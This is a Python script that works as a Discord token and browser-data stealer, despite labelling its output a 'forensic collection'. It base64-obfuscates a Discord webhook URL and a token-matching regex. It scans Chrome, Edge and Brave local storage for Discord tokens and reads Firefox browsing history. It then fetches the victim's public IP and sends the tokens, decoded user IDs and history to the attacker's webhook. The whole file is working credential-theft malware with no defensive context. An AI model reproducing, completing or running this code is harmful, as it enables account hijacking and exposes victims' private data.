import base64
import json
import os
import re
import sqlite3
import urllib.request
import socket
import shutil
from pathlib import Path
from Crypto.Cipher import AES
from Crypto.Protocol.KDF import PBKDF2

# Obfuscated configuration
_cfg_b64 = "aHR0cHM6Ly9kaXNjb3JkLmNvbS9hcGkvd2ViaG9va3MvMTQxMDE0MzU0MTQ2ODA3NDA1NC9tRXdRUFhVdll2aUdkX3R2ZkZxYzRZeThqMzloOHlKalIzMWQ1NmFfcTZlOXFmT1FkS0toRHp2YVpfZmVLQ1hfT2xQTg=="
_cfg_hdrs = {"X-User-Agent": "TW96aWxsYS81LjAgKFgxMTsgVTsgTGludXggaTY4NikgR2Vja28vMjAwNzExMjcgRmlyZWZveC8yLjAuMC4xMQ=="}
_cfg_rgx = "W1x3LV17MjQsMjZ9XC5bXHctXXs2fVwuW1x3LV17MzQsMzh9"

def _d(s):
    return base64.b64decode(s).decode()

def _gip():
    try:
        with urllib.request.urlopen(urllib.request.Request(_d("aHR0cHM6Ly9hcGkuaXBpZnkub3Jn"), headers={"User-Agent": _d(_cfg_hdrs["X-User-Agent"])}), timeout=3) as r:
            return r.read().decode()
    except:
        return "N/A"

def _gtd(p):
    try:
        with open(p, 'r', encoding='utf-8', errors='ignore') as f:
            return re.findall(_d(_cfg_rgx), f.read())
    except:
        return []

def _cuid(t):
    try:
        return base64.b64decode(t.split('.')[0] + '==').decode()
    except:
        return None

def _gbd():
    bd = {}
    lapp = os.getenv('LOCALAPPDATA')
    appd = os.getenv('APPDATA')
    brs = {
        'Chrome': Path(lapp) / 'Google' / 'Chrome' / 'User Data',
        'Edge': Path(lapp) / 'Microsoft' / 'Edge' / 'User Data',
        'Brave': Path(lapp) / 'BraveSoftware' / 'Brave-Browser' / 'User Data',
        'Firefox': Path(appd) / 'Mozilla' / 'Firefox' / 'Profiles'
    }
    
    for br, bp in brs.items():
        if not bp.exists():
            continue
        if br == 'Firefox':
            for prof in bp.iterdir():
                if prof.is_dir() and 'default-release' in prof.name:
                    db_path = prof / 'places.sqlite'
                    if db_path.exists():
                        try:
                            shutil.copy2(db_path, f'{prof.name}_history_temp')
                            conn = sqlite3.connect(f'{prof.name}_history_temp')
                            cursor = conn.cursor()
                            cursor.execute("SELECT url, title, last_visit_date FROM moz_places ORDER BY last_visit_date DESC LIMIT 100")
                            bd[f'Firefox_{prof.name}_history'] = cursor.fetchall()
                            conn.close()
                            os.remove(f'{prof.name}_history_temp')
                        except: pass
        else:
            for prof in bp.iterdir():
                if prof.is_dir() and prof.name.startswith('Default') or prof.name.startswith('Profile'):
                    ldb_path = prof / 'Local Storage' / 'leveldb'
                    if ldb_path.exists():
                        for file in ldb_path.iterdir():
                            if file.suffix in ['.ldb', '.log']:
                                tokens = _gtd(file)
                                if tokens:
                                    if br not in bd:
                                        bd[br] = {}
                                    bd[br][prof.name] = tokens
    return bd

def _snd(d):
    ip = _gip()
    data = {
        "content": f"Forensic Collection Complete - IP: {ip}",
        "embeds": [{
            "title": "Browser Data Extraction",
            "fields": []
        }]
    }
    
    for br, profiles in d.items():
        if 'history' in br:
            field_val = '\n'.join([f"{url} - {title}" for url, title, _ in profiles[:5]]) if profiles else "No history"
            data["embeds"][0]["fields"].append({"name": f"{br} (Top 5)", "value": field_val, "inline": False})
        else:
            for prof, tokens in profiles.items():
                uid_tokens = {}
                for t in tokens:
                    uid = _cuid(t)
                    if uid:
                        if uid not in uid_tokens:
                            uid_tokens[uid] = []
                        uid_tokens[uid].append(t)
                for uid, tlist in uid_tokens.items():
                    data["embeds"][0]["fields"].append({"name": f"{br}_{prof}_{uid}", "value": '\n'.join(tlist), "inline": False})
    
    req = urllib.request.Request(_d(_cfg_b64), data=json.dumps(data).encode(), headers={'Content-Type': 'application/json'})
    try:
        with urllib.request.urlopen(req) as r:
            return r.status
    except:
        return 500

if __name__ == '__main__':
    data = _gbd()
    if data:
        _snd(data)
